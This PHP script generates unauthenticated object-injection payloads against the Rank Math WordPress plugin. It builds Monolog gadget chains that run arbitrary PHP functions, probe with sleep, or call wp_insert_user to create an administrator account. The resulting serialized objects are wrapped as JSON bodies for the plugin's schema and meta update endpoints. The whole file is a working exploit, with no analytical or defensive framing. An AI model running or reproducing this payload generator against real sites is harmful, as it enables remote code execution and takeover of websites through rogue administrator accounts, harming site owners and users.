<?php
/**
 * Rank Math <=1.0.228 unauth object-injection payload generator.
 * usage:
 *   php gen_payload.php chain current,printf ARG [NS]
 *   php gen_payload.php sleep 2 [NS]
 *   php gen_payload.php user LOGIN PASS EMAIL [NS]
 * NS default "Monolog" (WP-Rocket <= 3.15). Prefixed build: "WP_Rocket\Dependencies\Monolog".
 * stdout: STEP1 updateSchemas JSON body. stderr: STEP2 updateMeta body.
 */
$bs = chr(92);
$args = array_slice($argv, 1);
$mode = array_shift($args);
$ns = 'Monolog';
$tail = end($args);
if ($tail !== false && $tail !== '' && (strpos($tail, $bs) !== false || $tail === 'Monolog')) {
    $ns = array_pop($args);
} elseif ($tail === 'Monolog') {
    array_pop($args);
}
$defs = 'namespace ' . $ns . $bs . 'Handler { class SyslogUdpHandler { public $socket; } class BufferHandler { public $handler; public $bufferSize=-1; public $buffer; public $level=100; public $initialized=true; public $bufferLimit=-1; public $processors; } class FingersCrossedHandler { public $handler; public $buffer; public $passthruLevel; } }';
eval($defs);
$SH = $ns . $bs . "Handler" . $bs . "SyslogUdpHandler";
$BH = $ns . $bs . "Handler" . $bs . "BufferHandler";
$FH = $ns . $bs . "Handler" . $bs . "FingersCrossedHandler";
if ($mode === 'chain') {
    $procs = explode(',', $args[0] ?? 'current');
    $buf = new $BH();
    $buf->handler = $buf;
    $buf->processors = $procs;
    $buf->buffer = [[$args[1] ?? 'id', 'level' => 100]];
    $top = new $SH();
    $top->socket = $buf;
    $obj = $top;
} elseif ($mode === 'sleep') {
    $buf = new $BH();
    $buf->handler = $buf;
    $buf->processors = ['current', 'sleep'];
    $buf->buffer = [[$args[0] ?? '3', 'level' => 100]];
    $top = new $SH();
    $top->socket = $buf;
    $obj = $top;
} elseif ($mode === 'user') {
    // wp_insert_user as a BufferHandler processor: flush calls
    // call_user_func('wp_insert_user', $record) with no wrapper class needed.
    $buf = new $BH();
    $buf->handler = $buf;
    $buf->processors = ['wp_insert_user'];
    $buf->buffer = [[
        'user_login' => $args[0] ?? 'artexops',
        'user_pass'  => $args[1] ?? 'Passw0rd!',
        'user_email' => $args[2] ?? 'ops@example.com',
        'role'       => 'administrator',
        'level' => 100,
    ]];
    $top = new $SH();
    $top->socket = $buf;
    $obj = $top;
} elseif ($mode === 'userdbg') {
    $buf = new $BH();
    $buf->handler = $buf;
    $buf->processors = ['wp_insert_user', 'var_dump'];
    $buf->buffer = [[
        'user_login' => $args[0] ?? 'artexops',
        'user_pass'  => $args[1] ?? 'Passw0rd!',
        'user_email' => $args[2] ?? 'ops@example.com',
        'role'       => 'administrator',
        'level' => 100,
    ]];
    $top = new $SH();
    $top->socket = $buf;
    $obj = $top;
} else {
    fwrite(STDERR, "modes: chain | sleep | user | userdbg" . PHP_EOL);
    exit(1);
}
$ao = new ArrayObject(['x' => $obj]);
$ser = serialize($ao);
$ser = str_replace($bs, $bs . $bs, $ser);
$body = ['objectType' => 'user', 'objectID' => 1, 'schemas' => ['new-1' => $ser]];
echo json_encode($body), PHP_EOL;
fwrite(STDERR, json_encode(['objectType' => 'user', 'objectID' => 1,
    'meta' => ['rank_math_delete_schema-MID' => '1']]) . PHP_EOL);
